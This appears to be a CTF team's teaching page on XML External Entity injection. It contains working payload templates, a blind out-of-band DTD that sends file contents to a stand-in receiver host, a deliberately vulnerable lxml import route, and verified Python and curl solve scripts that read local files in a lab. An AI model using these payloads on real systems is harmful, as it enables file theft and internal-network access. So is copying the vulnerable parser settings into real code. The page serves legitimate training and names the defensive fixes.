# XML External Entity Injection (XXE)

> **Category:** Web · Server-side · **Difficulty:** Intermediate · **Lab demo:** `solves/s22_xxe.py` (verified ✔, lxml)
> **Related:** [15 SSRF](../../challenge-types/server-side-request-forgery/README.md) · [19 File upload](../../challenge-types/file-upload-vulnerabilities/README.md)
> **Practice first:** exercise W22 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** An XML parser processes a Document Type Definition (DTD) from user-supplied XML and **resolves external entities**, so `<!ENTITY x SYSTEM "file:///etc/passwd">` pulls a local file (or a URL) into the document.
- **Objective:** Read local files, perform SSRF, or exfiltrate data out-of-band when nothing is reflected.
- **Concepts:** XML DTDs, internal vs external entities, parameter entities, parser configuration.
- **Why organisers use it:** XML hides in many places (SOAP, SVG, DOCX/XLSX, SAML, RSS imports), and the escalation ladder from reflected to blind to out-of-band is educational.
- **Difficulty:** Intermediate (reflected) to Advanced (blind OOB, error-based).

## Recognition
- **Signals:** Requests with `Content-Type: application/xml` or `text/xml`; SOAP endpoints; upload features accepting `.svg`, `.docx`, `.xlsx`, `.xml`, `.gpx`, `.kml`; "import" features (RSS, sitemap); responses that echo XML element values.
- **Try:** switch a JSON endpoint to XML (`Content-Type: application/xml`); some frameworks accept both.
- **Descriptions:** "Import your products from XML", "Upload your SVG logo", "Our SOAP API".

## Prerequisites
- **Essential**
  - **Entity:** a named placeholder. `<!ENTITY t "text">` then `&t;` expands to `text` (internal).
  - **External entity:** `<!ENTITY x SYSTEM "file:///etc/hostname">`. The parser fetches the URI content.
  - It must appear in an element whose value the app **returns** (reflected XXE).
- **Helpful**
  - Parameter entities (`%x;`) only work inside the DTD; they're used to build out-of-band payloads.
  - PHP `php://filter/convert.base64-encode/resource=` inside the SYSTEM URI, to read files containing `<` or `&` that would break XML.
  - Java parsers allow `jar:` and `netdoc:`; directory listing via `file:///` on some Java versions.
- **Advanced:** Blind out-of-band (external DTD on your server that defines an entity sending data in a URL); error-based (a nonexistent file path containing the data, shown in the parser error); XInclude (`<xi:include href="file:///etc/passwd" parse="text"/>`) when you control only a fragment, not the DOCTYPE.

## Tools
| Tool | Use | Command |
|---|---|---|
| curl / Burp | Send raw XML | `curl -X POST -H 'Content-Type: application/xml' --data-binary @x.xml http://t/xml/import` |
| Receiver + HTTP server | Host external DTD; receive OOB data | `python3 -m http.server` / interactsh |
| XXEinjector | Automate OOB exfil | `ruby XXEinjector.rb --host=R --file=req.txt --path=/etc/passwd --oob=http` |
| For DOCX/XLSX | unzip, edit `word/document.xml`, rezip | `zip -r evil.docx .` |

### Scripts and automation
- **Payload templates:**
  ```xml
  <!-- reflected file read -->
  <?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]><root><name>&x;</name></root>

  <!-- PHP: base64 to survive special characters -->
  <!DOCTYPE d [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">]>

  <!-- XInclude when you can't control DOCTYPE -->
  <foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
  ```
- **Blind OOB:** host `evil.dtd`:
  ```xml
  <!ENTITY % f SYSTEM "file:///etc/hostname">
  <!ENTITY % w "<!ENTITY &#x25; e SYSTEM 'http://R/x?d=%f;'>">
  %w; %e;
  ```
  and send `<!DOCTYPE d [<!ENTITY % r SYSTEM "http://R/evil.dtd"> %r;]><d/>`.

## Solving workflow
1. **Send a normal XML document** and find which element values come back in the response.
2. **Test DTD processing with an internal entity:** `<!DOCTYPE d [<!ENTITY t "expanded!">]>` and `&t;` in a reflected element. *Expect:* `expanded!`. *Interpret:* DTDs are processed. If not, try XInclude, then give up on XXE.
3. **External entity with a harmless known file:** `file:///etc/hostname` (single line, no special characters).
4. **Read target files:** the flag path (from challenge hints or source), app config. If the file has `<`/`&`, use `php://filter/convert.base64-encode/resource=` (PHP) or CDATA tricks (OOB).
5. **No reflection?** Go blind: an external DTD on your server, with parameter entities that send the file content to your receiver.
6. **SSRF via XXE:** `SYSTEM "http://127.0.0.1:PORT/"` reaches internal services ([15](../../challenge-types/server-side-request-forgery/README.md)).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Bulk-import product names with our XML importer."* Target: `POST http://localhost:5000/xml/import`.

**Vulnerable code** (entities resolved explicitly):
<!-- BEGIN lab-source routes/injection.py:xml_import -->
_Vulnerable code: `challenges/web/scripts/lab/routes/injection.py`_

```python
@bp.post("/xml/import")
def xml_import():
    parser = etree.XMLParser(resolve_entities=True, load_dtd=True, no_network=True)
    try:
        root = etree.fromstring(request.get_data(), parser)
    except etree.XMLSyntaxError as e:
        return {"error": str(e)}, 400
    items = [el.text for el in root.iter("name")]
    return {"imported": items}
```
<!-- END lab-source routes/injection.py:xml_import -->

**Solve script:**
<!-- BEGIN demo-code s22 -->
_File: `challenges/web/scripts/lab/solves/s22_xxe.py`_

```python
"""22 XXE: an external entity pointing at a local file, echoed back through <name>."""
from pathlib import Path
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/xml/import"
FLAG_FILE = (Path(__file__).resolve().parent.parent / "secret" / "xxe_flag.txt").as_posix()

step("Normal use")
r = requests.post(URL, data="<items><name>widget</name></items>")
show("normal", r.text)

step("Internal entity: does the parser expand DTD entities at all?")
xml = '<?xml version="1.0"?><!DOCTYPE d [<!ENTITY t "expanded!">]><items><name>&t;</name></items>'
show("internal entity", requests.post(URL, data=xml).text)

step("External entity with file://")
for target in ["/etc/hostname", FLAG_FILE]:
    xml = (f'<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file://{target}">]>'
           f"<items><name>&x;</name></items>")
    r = requests.post(URL, data=xml)
    show(target, r.text)
done(find_flag(r.text))
```
<!-- END demo-code s22 -->

**Actual output:**
<!-- BEGIN demo-output s22 -->
```text
$ python3 solves/s22_xxe.py
[*] Normal use
    normal: {"imported":["widget"]}
[*] Internal entity: does the parser expand DTD entities at all?
    internal entity: {"imported":["expanded!"]}
[*] External entity with file://
    /etc/hostname: {"imported":["vm\n"]}
    /home/claude/ctf-team-knowledge/challenges/web/scripts/lab/secret/xxe_flag.txt: {"imported":["FLAG{external_entities_read_files}\n"]}
[+] FLAG: FLAG{external_entities_read_files}
```
<!-- END demo-output s22 -->

**Interpretation:** `<name>` values are echoed in `imported`. The internal entity expanded, so DTDs are processed. `file:///etc/hostname` returned `vm`, proving file read. The flag file's absolute path (from the challenge; in practice from source or a hint) returned the flag. The parser has `no_network=True`; in a separate check, an `http://` entity with these options failed with `Attempt to load network entity`, while `file://` worked as shown. "No network" is not "no external entities".

**Why it works:** `resolve_entities=True, load_dtd=True` tells lxml to honour the attacker's DTD. Safe parsing disables DTDs entirely (`defusedxml`, or `resolve_entities=False`).

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s22 -->
_File: `challenges/web/scripts/lab/solves/s22_xxe.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 22 XXE from a Kali terminal: POST XML with curl --data-binary; first an internal entity, then file://.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/xml/import
F=$(cd ../secret && pwd)/xxe_flag.txt          # in a real challenge: /etc/passwd, /flag, the app's path from errors
curl -s --data-binary '<?xml version="1.0"?><!DOCTYPE d [<!ENTITY t "expanded!">]><items><name>&t;</name></items>' $U; echo
curl -s --data-binary '<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/hostname">]><items><name>&x;</name></items>' $U; echo
curl -s --data-binary "<?xml version=\"1.0\"?><!DOCTYPE d [<!ENTITY x SYSTEM \"file://$F\">]><items><name>&x;</name></items>" $U | tee /tmp/wk/w22; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w22 | head -1)"
```
<!-- END demo-kali s22 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s22 -->
```text
$ bash solves/s22_xxe.sh
{"imported":["expanded!"]}

{"imported":["vm\n"]}

{"imported":["FLAG{external_entities_read_files}\n"]}

[+] FLAG: FLAG{external_entities_read_files}
```
<!-- END demo-kali-output s22 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Entity in a non-reflected element:** find which fields are echoed first.
- **Files with `<` or `&`:** break the XML ("parse error") and need base64 or CDATA OOB.
- **Wrong Content-Type:** the endpoint may only parse XML with `application/xml`.
- **Expecting network entities when `no_network` is set:** use `file://` only, or other parsers.
- **Dead end:** internal entities don't expand (DTD disabled) and XInclude doesn't work. XXE is mitigated.

### Advanced techniques and variations
- **SVG upload XXE:** `<svg><!DOCTYPE …><text>&x;</text></svg>`, where the server renders the SVG to PNG and the file contents appear in the image.
- **DOCX/XLSX:** inject into `word/document.xml` or `xl/sharedStrings.xml`, then rezip.
- **Error-based (local DTD reuse):** redefine an entity from a system DTD (e.g. `/usr/share/yelp/dtd/docbookx.dtd`) to trigger errors containing file data.
- **Billion laughs:** DoS. Never use it on shared CTF infrastructure.

## Quick reference
| | |
|---|---|
| **Recognise** | XML bodies, SOAP, SVG/DOCX upload, "import XML" |
| **First 3 actions** | find echoed element · internal entity test · `file:///etc/hostname` |
| **Tools** | curl/Burp, receiver + hosted DTD, XXEinjector |
| **Key payloads** | `<!DOCTYPE d [<!ENTITY x SYSTEM "file:///flag">]>` · `php://filter/convert.base64-encode/resource=` · XInclude |
| **Next steps** | blind → OOB DTD · `http://127.0.0.1` → SSRF |
| **Pitfalls** | non-reflected fields, special characters, Content-Type |
